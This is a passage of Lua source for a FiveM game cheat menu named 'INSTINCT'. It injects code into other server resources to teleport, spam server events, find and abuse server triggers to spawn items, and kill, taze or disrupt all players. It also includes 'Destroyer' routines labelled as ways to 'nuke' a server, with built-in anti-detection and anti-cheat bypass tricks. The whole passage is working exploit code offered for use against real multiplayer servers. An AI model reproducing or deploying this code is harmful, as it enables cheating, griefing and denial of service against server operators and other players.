                                if GetResourceState("jg-mechanic") == "started" then
                                    executeCode('jg-mechanic', string.format([[
                                        local ped = PlayerPedId()
                                        local vehicle = GetVehiclePedIsIn(ped, false)
                                        local nitroAmount = %s

                                        if vehicle and vehicle ~= 0 then
                                            SafeRunNative(TriggerServerEvent, '__ox_cb_jg-mechanic:server:install-new-bottle', "jg-mechanic", "jg-mechanic:server:install-new-bottle:11050") 
                                            SafeRunNative(TriggerServerEvent, 'ox_lib:validateCallback', "jg-mechanic:server:install-new-bottle", "jg-mechanic", "jg-mechanic:server:install-new-bottle:11050")
                                            
                                            local nitrousProps = {
                                                nitrousInstalledBottles = nitroAmount,
                                                nitrousFilledBottles = nitroAmount,
                                                nitrousCapacity = 10.0
                                            }
                                            
                                            exports['jg-mechanic']:setVehicleProperties(vehicle, nitrousProps, true)
                                        end
                                    ]], value))
                                else
                                    self:Notify("info", "INSTINCT", "No found script.", 3000)
                                end
                            end
                        },
                    }
                },
            }
        },
        {
            icon = 'ph-map-pin',
            label = "Teleport Options",
            type = "subMenu",
            categories = {
                {
                    label = "Teleport",
                    tabs = {
                        {
                            type = "button",
                            label = "Teleport to Waypoint",
                            icon = "",
                            onSelect = function()
                                executeCode('any', [[
                                    local function getSafeGroundZ(x, y, fallbackZ)
                                        local foundGround, groundZ = false, fallbackZ

                                        for height = 0.0, 1000.0, 25.0 do
                                            foundGround, groundZ = GetGroundZFor_3dCoord(x, y, height, false)
                                            if foundGround then
                                                return groundZ + 1.0
                                            end
                                        end

                                        return fallbackZ + 1.0
                                    end

                                    local blip = GetFirstBlipInfoId(8)
                                    if not DoesBlipExist(blip) then
                                        return
                                    end

                                    local coords = GetBlipInfoIdCoord(blip)
                                    local ped = PlayerPedId()
                                    if not DoesEntityExist(ped) then
                                        return
                                    end

                                    local safeZ = getSafeGroundZ(coords.x, coords.y, coords.z)

                                    local entityToCheck = ped
                                    if IsPedInAnyVehicle(ped, false) then
                                        entityToCheck = GetVehiclePedIsIn(ped, false)
                                    end

                                    SafeRunNative(RequestCollisionAtCoord, coords.x, coords.y, safeZ)
                                    SafeRunNative(FreezeEntityPosition, entityToCheck, true)
                                    SafeRunNative(SetPedCoordsKeepVehicle, ped, coords.x, coords.y, safeZ)

                                    local startTime = GetGameTimer()
                                    while (GetGameTimer() - startTime) < 5000 do
                                        SafeRunNative(RequestCollisionAtCoord, coords.x, coords.y, safeZ)

                                        if HasCollisionLoadedAroundEntity(entityToCheck) then
                                            break
                                        end

                                        SafeRunNative(Wait, 50)
                                    end

                                    SafeRunNative(FreezeEntityPosition, entityToCheck, false)
                                ]])
                            end
                        },
                        {
                            type = "button",
                            label = "Teleport to Grove",
                            icon = "",
                            onSelect = function()
                                executeCode('any', [[
                                    local targetX, targetY, targetZ = 100.0, -1940.0, 20.3

                                    local function getSafeGroundZ(x, y, fallbackZ)
                                        local foundGround, groundZ = false, fallbackZ

                                        for height = 0.0, 1000.0, 25.0 do
                                            foundGround, groundZ = GetGroundZFor_3dCoord(x, y, height, false)
                                            if foundGround then
                                                return groundZ + 1.0
                                            end
                                        end

                                        return fallbackZ + 1.0
                                    end

                                    local ped = PlayerPedId()
                                    if not DoesEntityExist(ped) then
                                        return
                                    end

                                    local entityToTeleport = ped
                                    if IsPedInAnyVehicle(ped, false) then
                                        entityToTeleport = GetVehiclePedIsIn(ped, false)
                                    end

                                    local safeZ = getSafeGroundZ(targetX, targetY, targetZ)
                                    SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, true)
                                    SafeRunNative(SetEntityCoords, entityToTeleport, targetX, targetY, safeZ, false, false, false, true)
                                    
                                    local startTime = GetGameTimer()
                                    while (GetGameTimer() - startTime) < 5000 do
                                        SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                        if HasCollisionLoadedAroundEntity(entityToTeleport) then
                                            break
                                        end

                                        SafeRunNative(Wait, 50)
                                    end

                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, false)
                                ]])
                            end
                        },
                        {
                            type = "button",
                            label = "Teleport to Legion Square",
                            icon = "",
                            onSelect = function()
                                executeCode('any', [[
                                    local targetX, targetY, targetZ = 224.17, -869.13, 30.49

                                    local function getSafeGroundZ(x, y, fallbackZ)
                                        local foundGround, groundZ = false, fallbackZ
                                        for height = 0.0, 1000.0, 25.0 do
                                            foundGround, groundZ = GetGroundZFor_3dCoord(x, y, height, false)
                                            if foundGround then
                                                return groundZ + 1.0
                                            end
                                        end
                                        return fallbackZ + 1.0
                                    end

                                    local ped = PlayerPedId()
                                    if not DoesEntityExist(ped) then return end

                                    local entityToTeleport = ped
                                    if IsPedInAnyVehicle(ped, false) then
                                        entityToTeleport = GetVehiclePedIsIn(ped, false)
                                    end

                                    local safeZ = getSafeGroundZ(targetX, targetY, targetZ)

                                    SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, true)
                                    SafeRunNative(SetEntityCoords, entityToTeleport, targetX, targetY, safeZ, false, false, false, true)

                                    local startTime = GetGameTimer()
                                    while (GetGameTimer() - startTime) < 5000 do
                                        SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                        if HasCollisionLoadedAroundEntity(entityToTeleport) then
                                            break
                                        end
                                        SafeRunNative(Wait, 50)
                                    end

                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, false)
                                ]])
                            end
                        },
                        {
                            type = "button",
                            label = "Teleport to Mount Chilliad",
                            icon = "",
                            onSelect = function()
                                executeCode('any', [[
                                    local targetX, targetY, targetZ = 501.64, 5604.94, 797.90

                                    local function getSafeGroundZ(x, y, fallbackZ)
                                        local foundGround, groundZ = false, fallbackZ
                                        for height = 0.0, 1000.0, 25.0 do
                                            foundGround, groundZ = GetGroundZFor_3dCoord(x, y, height, false)
                                            if foundGround then
                                                return groundZ + 1.0
                                            end
                                        end
                                        return fallbackZ + 1.0
                                    end

                                    local ped = PlayerPedId()
                                    if not DoesEntityExist(ped) then return end

                                    local entityToTeleport = ped
                                    if IsPedInAnyVehicle(ped, false) then
                                        entityToTeleport = GetVehiclePedIsIn(ped, false)
                                    end

                                    local safeZ = getSafeGroundZ(targetX, targetY, targetZ)

                                    SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, true)
                                    SafeRunNative(SetEntityCoords, entityToTeleport, targetX, targetY, safeZ, false, false, false, true)

                                    local startTime = GetGameTimer()
                                    while (GetGameTimer() - startTime) < 5000 do
                                        SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                        if HasCollisionLoadedAroundEntity(entityToTeleport) then
                                            break
                                        end
                                        SafeRunNative(Wait, 50)
                                    end

                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, false)
                                ]])
                            end
                        },
                        {
                            type = "button",
                            label = "Teleport to Paleto Bay",
                            icon = "",
                            onSelect = function()
                                executeCode('any', [[
                                    local targetX, targetY, targetZ = 108.62, 6612.87, 32.00

                                    local function getSafeGroundZ(x, y, fallbackZ)
                                        local foundGround, groundZ = false, fallbackZ
                                        for height = 0.0, 1000.0, 25.0 do
                                            foundGround, groundZ = GetGroundZFor_3dCoord(x, y, height, false)
                                            if foundGround then
                                                return groundZ + 1.0
                                            end
                                        end
                                        return fallbackZ + 1.0
                                    end

                                    local ped = PlayerPedId()
                                    if not DoesEntityExist(ped) then return end

                                    local entityToTeleport = ped
                                    if IsPedInAnyVehicle(ped, false) then
                                        entityToTeleport = GetVehiclePedIsIn(ped, false)
                                    end

                                    local safeZ = getSafeGroundZ(targetX, targetY, targetZ)

                                    SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, true)
                                    SafeRunNative(SetEntityCoords, entityToTeleport, targetX, targetY, safeZ, false, false, false, true)

                                    local startTime = GetGameTimer()
                                    while (GetGameTimer() - startTime) < 5000 do
                                        SafeRunNative(RequestCollisionAtCoord, targetX, targetY, safeZ)
                                        if HasCollisionLoadedAroundEntity(entityToTeleport) then
                                            break
                                        end
                                        SafeRunNative(Wait, 50)
                                    end

                                    SafeRunNative(FreezeEntityPosition, entityToTeleport, false)
                                ]])
                            end
                        },
                    }
                },
            }
        },
        {
            icon = "ph ph-globe",
            label = "Server Options",
            type = "subMenu",
            categories = {
                {
                    label = "Triggers",
                    tabs = {
                        { type = "checkbox", label = "Server Console Spam", checked = false,
                            onSelect = function(checked)
                                if checked then
                                    Injection(GetResourceState("monitor") == "started" and "monitor" or GetResourceState("WaveShield") == "started" and "WaveShield" or "any", [[
                                        if not _G.INSTINCTServerConsoleSpamInitialized then
                                            _G.INSTINCTServerConsoleSpamEnabled = true
                                            _G.INSTINCTServerConsoleSpamInitialized = true

                                            local function HookNative(nativeName, newFunction)
                                                local originalNative = _G[nativeName]
                                                if not originalNative or type(originalNative) ~= "function" then return end
                                                _G[nativeName] = function(...)
                                                    return newFunction(originalNative, ...)
                                                end
                                            end

                                            HookNative("CreateThread", function(fn, cb) return fn(cb) end)
                                            HookNative("Wait", function(fn, ms) return fn(ms) end)
                                            HookNative("TriggerEvent", function(fn, ...) return fn(...) end)
                                            HookNative("TriggerServerEvent", function(fn, ...) return fn(...) end)

                                            if not _G.INSTINCT then
                                                _G.INSTINCT = {
                                                    TEvent = function(e, ...) return TriggerEvent(e, ...) end,
                                                    TSEvent = function(e, ...) return TriggerServerEvent(e, ...) end
                                                }
                                            end

                                            local function initFlow(cb)
                                                local co = coroutine.create(cb)
                                                local ok, err
                                                while coroutine.status(co) ~= "dead" do
                                                    ok, err = coroutine.resume(co)
                                                    if not ok then
                                                        break
                                                    end
                                                    Citizen.Wait(0)
                                                end
                                            end

                                            initFlow(function()
                                                Citizen.Wait(500) -- Anti-detection delay
                                                while _G.INSTINCTServerConsoleSpamInitialized do
                                                    if not _G.INSTINCTServerConsoleSpamEnabled then
                                                        Citizen.Wait(500)
                                                    else
                                                        _G.INSTINCT.TSEvent("playerLoaded")
                                                        Citizen.Wait(75)
                                                    end
                                                end
                                            end)
                                        else
                                            _G.INSTINCTServerConsoleSpamEnabled = true
                                        end
                                    ]])
                                else
                                    Injection(GetResourceState("monitor") == "started" and "monitor" or GetResourceState("WaveShield") == "started" and "WaveShield" or "any", [[
                                        _G.INSTINCTServerConsoleSpamEnabled = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "button",
                            label = "Triggers Finder (F8)",
                            onSelect = function()
                                MachoInjectResourceRaw(targetSafeRes, [[
                                    local allEvents = {}
                                    local eventCount = 0
                                    
                                    local numResources = GetNumResources()
                                    
                                    for i = 0, numResources - 1 do
                                        local resourceName = GetResourceByFindIndex(i)
                                        
                                        if specificResource and resourceName ~= specificResource then
                                            goto continue
                                        end
                                        
                                        if resourceName and GetResourceState(resourceName) == "started" then
                                            local numClientScripts = GetNumResourceMetadata(resourceName, 'client_script')
                                            if numClientScripts and numClientScripts > 0 then
                                                for j = 0, numClientScripts - 1 do
                                                    local scriptPath = GetResourceMetadata(resourceName, 'client_script', j)
                                                    if scriptPath then
                                                        local success, scriptContent = pcall(function()
                                                            return LoadResourceFile(resourceName, scriptPath)
                                                        end)
                                                        
                                                        if success and scriptContent then
                                                            for eventName in scriptContent:gmatch('TriggerServerEvent%s*%(%s*["\']([^"\']+)["\']') do
                                                                if not allEvents[eventName] then
                                                                    allEvents[eventName] = {resource = resourceName, script = scriptPath}
                                                                    eventCount = eventCount + 1
                                                                end
                                                            end
                                                        end
                                                    end
                                                end
                                            end
                                            
                                            local numSharedScripts = GetNumResourceMetadata(resourceName, 'shared_script')
                                            if numSharedScripts and numSharedScripts > 0 then
                                                for j = 0, numSharedScripts - 1 do
                                                    local scriptPath = GetResourceMetadata(resourceName, 'shared_script', j)
                                                    if scriptPath then
                                                        local success, scriptContent = pcall(function()
                                                            return LoadResourceFile(resourceName, scriptPath)
                                                        end)
                                                        
                                                        if success and scriptContent then
                                                            for eventName in scriptContent:gmatch('TriggerServerEvent%s*%(%s*["\']([^"\']+)["\']') do
                                                                if not allEvents[eventName] then
                                                                    allEvents[eventName] = {resource = resourceName, script = scriptPath}
                                                                    eventCount = eventCount + 1
                                                                end
                                                            end
                                                        end
                                                    end
                                                end
                                            end
                                        end
                                        
                                        ::continue::
                                    end
                                    
                                    local sortedEvents = {}
                                    for eventName, data in pairs(allEvents) do
                                        table.insert(sortedEvents, {name = eventName, resource = data.resource, script = data.script})
                                    end
                                    
                                    table.sort(sortedEvents, function(a, b)
                                        return a.name < b.name
                                    end)
                                    
                                    if eventCount == 0 then
                                        print("^1[TRIGGERS FINDER] No TriggerServerEvent found!")
                                    else
                                        print("^2[FOUND] " .. eventCount .. " TriggerServerEvent (ready to use):")
                                        print("^3========================================")
                                        
                                        for idx, event in ipairs(sortedEvents) do
                                            local readyToUse = string.format('TriggerServerEvent("%s")', event.name)
                                            print(string.format("^5[%d] ^2%s ^7(^3%s^7)", idx, readyToUse, event.resource))
                                        end
                                    end
                                    
                                    print("^3========================================")
                                    print("^2[TRIGGERS FINDER] Scan complete! Copy-paste the triggers above.")
                                    
                                    _G._FoundServerEvents = sortedEvents
                                ]])
                            end
                        },
                        { type = "divider", label = "Server Exploit" },
                        {
                            type = "button",
                            label = "Give Item #1",
                            onSelect = function()
                                INSTINCT:HideUI()

                                local function GetInput(title, default)
                                    local result = nil
                                    local done = false

                                    KeyboardInput(title, default or "", function(val)
                                        result = val
                                        done = true
                                    end, "typeable")

                                    while not done do
                                        Wait(0)
                                    end

                                    return result
                                end

                                local itemName = GetInput("Item Name", "")
                                if not itemName or itemName == "" then
                                    INSTINCT:Notify("error", "INSTINCT", "No item name entered", 3000)
                                    INSTINCT:ShowUI()
                                    return
                                end

                                local inputCount = GetInput("Item Count", "1")
                                local itemCount = tonumber(inputCount)
                                if not itemCount or itemCount < 1 then
                                    itemCount = 1
                                end

                                itemName  = tostring(itemName or "")
                                itemCount = tonumber(itemCount or 1)

                                local success, err = pcall(function()
                                    if GetResourceState("gxvin-grindings") == 'started' then
                                        MachoInjectResourceRaw("gxvin-grindings", string.format([[
                                            local function Gimme(item, amount)
                                                TriggerServerEvent('event:ʓʰɠʃʍ', item, amount)
                                            end
                                            Gimme("%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("esx_tacojob") == 'started' then
                                        MachoInjectResourceRaw("esx_tacojob", string.format([[
                                            local function Gimme(item, amount)
                                                TriggerServerEvent('leo_taco:add', 'atad', item, amount)
                                            end
                                            Gimme("%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("cfx-hu-business") == 'started' then
                                        MachoInjectResourceRaw("cfx-hu-business", string.format([[
                                            local function Gimme(item, quantity)
                                                TriggerServerEvent('cfx-hu-business:AddItem', {item = 'burger', value = 1}, item, quantity, 1, GlobalState.Token)
                                            end
                                            Gimme("%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("cfx-cs-business") == 'started' then
                                        MachoInjectResourceRaw("cfx-hu-business", string.format([[
                                            local function Gimme(item, quantity)
                                                TriggerServerEvent('cfx-cs-business:AddItem', {item = 'burger', value = 1}, item, quantity, 1, GlobalState.Token)
                                            end
                                            Gimme("%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("gfx-business") == 'started' then
                                        MachoInjectResourceRaw("gfx-business", string.format([[
                                            local function Gimme(item, quantity)
                                                TriggerServerEvent('gfx-business:AddItem', {item = 'burger', value = 1}, item, quantity, 1, GlobalState.Token)
                                            end
                                            Gimme("%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("jim-lumberjack") == 'started' then
                                        MachoInjectResource2(NewThreadNs, 'jim-lumberjack', string.format([[
                                            toggleItem(true, "%s", %d)
                                        ]], itemName, itemCount))
                                    elseif GetResourceState("wasabi_ambulance") == 'started' then
                                        MachoInjectResource2(NewThreadNs, 'wasabi_ambulance', string.format([[ 
                                            _G.INSTINCTBypass = function(setFunc, ...)
                                                local stateName = math.random(999999, 999999999)..GetCurrentResourceName()..GetGameTimer()
                                                LocalPlayer.state:set(stateName, setFunc, false)
                                                LocalPlayer.state[stateName](...)
                                            end
                                            local function INSTINCTSpawn()
                                                _G.INSTINCTBypass(wsb.awaitServerCallback, 'wasabi_ambulance:gItem', '%s')
                                                Wait(15)
                                            end
                                            for i = 1, %d do
                                                INSTINCTSpawn()
                                                Wait(15)
                                            end
                                        ]], itemName, itemCount))
                                    end
                                end)

                                if not success then
                                    INSTINCT:Notify("error", "INSTINCT", "String format failed — check console", 4000)
                                else
                                    INSTINCT:Notify("success", "INSTINCT", "Item Sent", 4000)
                                end

                                INSTINCT:ShowUI()
                            end
                        },
        
                        { type = "divider", label = "City Exploit" },
                    }
                },
                {
                    label = "Destroyer",
                    tabs = {
                        { type = "divider", label = "Lua Exploit" },
                        {
                            type = "button",
                            label = "Attach Crazy Cars On All",
                            desc = 'best method to destroy server',
                            onSelect = function()
                                MachoInjectResourceRaw(targetRes, [[
                                    function spawnVehicleForPlayer(playerId)
                                        local vehicleName = "trash"

                                        RequestModel(vehicleName)
                                        while not HasModelLoaded(vehicleName) do
                                            Citizen.Wait(2000)
                                        end

                                        local playerPed = GetPlayerPed(playerId)
                                        local playerCoords = GetEntityCoords(playerPed)
                                        local vehicle = CreateVehicle(vehicleName, playerCoords.x, playerCoords.y, playerCoords.z, 0.0, true, false)
                                        SetEntityAsNoLongerNeeded(vehicle)
                                        SetModelAsNoLongerNeeded(vehicleName)
                                    end

                                    Citizen.CreateThread(function()
                                        while true do
                                            Citizen.Wait(2000)

                                            local players = {}

                                            for _, playerId in ipairs(GetActivePlayers()) do
                                                local playerName = GetPlayerName(playerId)
                                                table.insert(players, { id = playerId, name = playerName })
                                            end

                                            for _, player in ipairs(players) do
                                                spawnVehicleForPlayer(player.id)
                                            end
                                        end
                                    end)
                                ]])
                            end
                        },
                        {
                            type = "button",
                            label = "Attach Crazy Cars On All V2",
                            desc = 'this will nuke server',
                            onSelect = function()
                                MachoInjectResourceRaw(targetRes, [[

                                local entityEnumerator = {
                                    __gc = function(enum)
                                        if enum.destructor and enum.handle then
                                            enum.destructor(enum.handle)
                                        end
                                        enum.destructor = nil
                                        enum.handle = nil
                                    end
                                }

                                local function EnumerateEntities(initFunc, moveFunc, disposeFunc)
                                    return coroutine.wrap(function()
                                        local iter, id = initFunc()
                                        if not id or id == 0 then
                                            disposeFunc(iter)
                                            return
                                        end

                                        local enum = {handle = iter, destructor = disposeFunc}
                                        setmetatable(enum, entityEnumerator)

                                        local next = true
                                        repeat
                                            coroutine.yield(id)
                                            next, id = moveFunc(iter)
                                        until not next

                                        enum.destructor, enum.handle = nil, nil
                                        disposeFunc(iter)
                                    end)
                                end

                                local function RequestControlOnce(entity)
                                    if NetworkHasControlOfEntity(entity) then
                                        return true
                                    end
                                    SetNetworkIdCanMigrate(NetworkGetNetworkIdFromEntity(entity), true)
                                    return NetworkRequestControlOfEntity(entity)
                                end

                                local function EnumerateVehicles()
                                    return EnumerateEntities(FindFirstVehicle, FindNextVehicle, EndFindVehicle)
                                end

                                GetAllVehicles = function(delay, callback)
                                    if delay == nil then
                                        delay = 0
                                    end
                                    Citizen.CreateThread(function()
                                        for k in EnumerateVehicles() do
                                            Citizen.Wait(delay)
                                            callback(k)
                                        end
                                        return
                                    end)
                                end

                                local a = true
                                Citizen.CreateThread(function()
                                    while a do
                                        Citizen.Wait(200)

                                        local lista = GetActivePlayers()
                                        for i=1, #lista do
                                            id = lista[i]
                                            ped = GetPlayerPed(id)
                                            if ped ~= GetPlayerPed(-1) then
                                                GetAllVehicles(5, function(carId)
                                                    if DoesEntityExist(carId) then
                                                        SetEntityInvincible(carId, true)
                                                        RequestControlOnce(carId)
                                                        FreezeEntityPosition(carId, false)
                                                        local vehicle = GetVehiclePedIsIn(ped, false)
                                                        StartVehicleHorn(carId, 25000, 1, true)
                                                        AttachEntityToEntity(carId, ped, GetPedBoneIndex(ped, 67086), -0.5, 0, 0, 0, 90.0, 3400.0, true, true, false, true, 1, true)
                                                    end
                                                end)
                                            end
                                            Citizen.Wait(50)
                                        end

                                    end
                                end)

                                ]])
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Bypass Safezones",
                            desc = "Allows you to bypass safezones.",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.BypassSafezoneActive = true
                                        Citizen.CreateThread(function()
                                            while _G.BypassSafezoneActive do
                                                Wait(0)
                                                NetworkSetFriendlyFireOption(true)
                                                SetCanAttackFriendly(PlayerPedId(), true, true)
                                                DisablePlayerFiring(PlayerPedId(), false)
                                                DisablePlayerFiring(PlayerPedId(), false)
                                                EnableAllControlActions(0)
                                                EnableAllControlActions(1)
                                                if IsPedInAnyVehicle(PlayerPedId(), false) then
                                                    local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                                                    local maxSpeed = 100.0
                                                    SetEntityMaxSpeed(vehicle, maxSpeed)
                                                    SetVehicleEnginePowerMultiplier(vehicle, 1.0)
                                                    SetVehicleEngineTorqueMultiplier(vehicle, 1.0)
                                                end
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.BypassSafezoneActive = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Kill Everyone",
                            checked = false,
                            desc = "Kills all players around you.",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw("any", [[
                                        _G.KillEveryoneLoop = true

                                        local weaponName = 'WEAPON_APPISTOL'
                                        local ammoAmount = 999

                                        CreateThread(function()
                                            local weapon = GetHashKey(weaponName)

                                            RequestWeaponAsset(weapon, 31, 26)
                                            while not HasWeaponAssetLoaded(weapon) and _G.KillEveryoneLoop do
                                                Wait(0)
                                            end

                                            while _G.KillEveryoneLoop do
                                                local selfPed = PlayerPedId()
                                                local selfCoords = GetEntityCoords(selfPed)

                                                GiveDelayedWeaponToPed(selfPed, weapon, ammoAmount, true)
                                                SetPedAmmo(selfPed, weapon, ammoAmount)

                                                local players = GetActivePlayers()
                                                for _, playerId in ipairs(players) do
                                                    local targetPed = GetPlayerPed(playerId)

                                                    if targetPed ~= selfPed and DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                                        local targetCoords = GetEntityCoords(targetPed)
                                                        local dist = #(selfCoords - targetCoords)

                                                        if dist < 350.0 then
                                                            local fromCoords = targetCoords + vector3(0.0, 0.0, 0.1)
                                                            ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, targetCoords.x, targetCoords.y, targetCoords.z, 999999, true, weapon, selfPed, true, false, 999999.0)

                                                            SetPedUsingActionMode(selfPed, true, -1, 1)
                                                            SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                                        end
                                                    end
                                                end
                                                Wait(0)
                                            end

                                            local ped = PlayerPedId()
                                            SetPedUsingActionMode(ped, false, -1, 'DEFAULT_ACTION')
                                            RemoveWeaponFromPed(ped, weapon)
                                            SetCurrentPedWeapon(ped, 'weapon_unarmed', true)
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw("any", [[
                                        _G.KillEveryoneLoop = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Taze Everyone",
                            checked = false,
                            desc = "Taze all players around you.",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw("any", [[
                                        _G.TazeEveryoneLoop = true

                                        local weaponName = 'weapon_stungun'
                                        local ammoAmount = 999

                                        CreateThread(function()
                                            local weapon = GetHashKey(weaponName)

                                            RequestWeaponAsset(weapon, 31, 26)
                                            while not HasWeaponAssetLoaded(weapon) and _G.TazeEveryoneLoop do
                                                Wait(0)
                                            end

                                            while _G.TazeEveryoneLoop do
                                                local selfPed = PlayerPedId()
                                                local selfCoords = GetEntityCoords(selfPed)

                                                GiveDelayedWeaponToPed(selfPed, weapon, ammoAmount, true)
                                                SetPedAmmo(selfPed, weapon, ammoAmount)

                                                local players = GetActivePlayers()
                                                for _, playerId in ipairs(players) do
                                                    local targetPed = GetPlayerPed(playerId)

                                                    if targetPed ~= selfPed and DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                                        local targetCoords = GetEntityCoords(targetPed)
                                                        local dist = #(selfCoords - targetCoords)

                                                        if dist < 350.0 then
                                                            local fromCoords = targetCoords + vector3(0.0, 0.0, 0.1)
                                                            ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, targetCoords.x, targetCoords.y, targetCoords.z, 0, true, weapon, selfPed, true, false, 999999.0)

                                                            SetPedUsingActionMode(selfPed, true, -1, 1)
                                                            SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                                        end
                                                    end
                                                end
                                                Wait(5000)
                                            end

                                            local ped = PlayerPedId()
                                            SetPedUsingActionMode(ped, false, -1, 'DEFAULT_ACTION')
                                            RemoveWeaponFromPed(ped, weapon)
                                            SetCurrentPedWeapon(ped, 'weapon_unarmed', true)
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw("any", [[
                                        _G.TazeEveryoneLoop = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Talk To Everyone",
                            checked = false,
                            desc = "Taze all players around you.",
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw("pma-voice", [[
                                        local fakeProximity = 999999.0
                                        NetworkSetTalkerProximity(fakeProximity)
                                        MumbleSetTalkerProximity(fakeProximity)
                                    ]])
                                else
                                    MachoInjectResourceRaw("pma-voice", [[
                                        NetworkSetTalkerProximity(3.0)
                                        MumbleSetTalkerProximity(3.0)
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Limb Players Around You",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    INSTINCT:Notify("success", "INSTINCT", "Limb Players Around You Enabled.", 3000)
                                    MachoInjectResource2(NewThreadNs, "any", [[
                                        local function setBypass(setFunc, ...)
                                            local stateName = math.random(999999, 999999999)..GetCurrentResourceName()..GetGameTimer()

                                            LocalPlayer.state:set(stateName, setFunc, false)
                                            return LocalPlayer.state[stateName](...)
                                        end
                                        _G.isLimbActive = true
                                        local function thread(fn)
                                            setBypass(CreateThread, fn)
                                        end
                                        thread(function()
                                            while _G.isLimbActive do
                                                local ped = setBypass(PlayerPedId)
                                                setBypass(SetEntityVisible, ped, false, false)
                                                setBypass(FreezeEntityPosition, ped, true)
                                                setBypass(TaskStartScenarioInPlace, ped, "WORLD_HUMAN_WELDING", 0, false)
                                                setBypass(Wait, 10)
                                                setBypass(ClearPedTasks, ped)
                                                setBypass(TaskStartScenarioInPlace, ped, "WORLD_HUMAN_WELDING", 0, true)
                                            end
                                            local ped = setBypass(PlayerPedId)
                                            setBypass(FreezeEntityPosition, ped, false)
                                            setBypass(ClearPedTasks, ped)
                                            setBypass(ClearPedTasksImmediately, ped)
                                            setBypass(SetEntityVisible, ped, true, true)
                                        end)
                                    ]])
                                else
                                    INSTINCT:Notify("error", "INSTINCT", "Limb Players Around You Disabled.", 3000)
                                    MachoInjectResource2(NewThreadNs, "any", [[
                                        local function setBypass(setFunc, ...)
                                            local stateName = math.random(999999, 999999999)..GetCurrentResourceName()..GetGameTimer()

                                            LocalPlayer.state:set(stateName, setFunc, false)
                                            return LocalPlayer.state[stateName](...)
                                        end
                                        setBypass(function() _G.isLimbActive = false end)
                                    ]])
                                end
                            end
                        },
                        { type = "divider", label = "Vehicle Chaos" },
                        {
                            type = "scrollable",
                            label = "Spawn Falling Vehicles",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "1 Car", "3 Cars", "5 Cars", "10 Cars", "Rain of Cars (20)" },
                            desc = "Drop random cars from the sky at your location.",
                            onSelect = function(value)
                                local count = 1
                                if value == "1 Car" then count = 1
                                elseif value == "3 Cars" then count = 3
                                elseif value == "5 Cars" then count = 5
                                elseif value == "10 Cars" then count = 10
                                elseif value == "Rain of Cars (20)" then count = 20
                                end
                                INSTINCT:Notify("info", "INSTINCT", "Spawning " .. count .. " Falling Vehicle(s)", 3000)
                                MachoInjectResourceRaw(targetRes, string.format([[
                                    local count = %d
                                    local playerCoords = GetEntityCoords(PlayerPedId())
                                    local vehicles = {"adder", "zentorno", "t20", "infernus", "cheetah", "turismor", "entity2", "osiris", "pfister811", "vagner", "nero", "autarch", "xa21", "deveste", "emerus", "krieger", "thrax", "furia", "tigon", "champion"}
                                    
                                    for i = 1, count do
                                        local vehicleName = vehicles[math.random(1, #vehicles)]
                                        local modelHash = GetHashKey(vehicleName)
                                        RequestModel(modelHash)
                                        while not HasModelLoaded(modelHash) do Wait(10) end
                                        
                                        local offsetX = math.random(-20, 20)
                                        local offsetY = math.random(-20, 20)
                                        local height = math.random(50, 100)
                                        local spawnCoords = vector3(playerCoords.x + offsetX, playerCoords.y + offsetY, playerCoords.z + height)
                                        
                                        local veh = CreateVehicle(modelHash, spawnCoords.x, spawnCoords.y, spawnCoords.z, math.random(0, 360), true, true)
                                        SetModelAsNoLongerNeeded(modelHash)
                                        
                                        -- Make visible to others
                                        NetworkRegisterEntityAsNetworked(veh)
                                        local netId = NetworkGetNetworkIdFromEntity(veh)
                                        SetNetworkIdCanMigrate(netId, true)
                                        SetNetworkIdExistsOnAllMachines(netId, true)
                                        SetEntityAsMissionEntity(veh, true, true)
                                        
                                        SetVehicleOnGroundProperly(veh)
                                        
                                        Wait(100)
                                    end
                                ]], count))
                            end
                        },
                        {
                            type = "scrollable-checkbox",
                            label = "Spawn Vehicle",
                            desc = "This will spawn vehicle to all players loop",
                            checked = false,
                            value = 1,
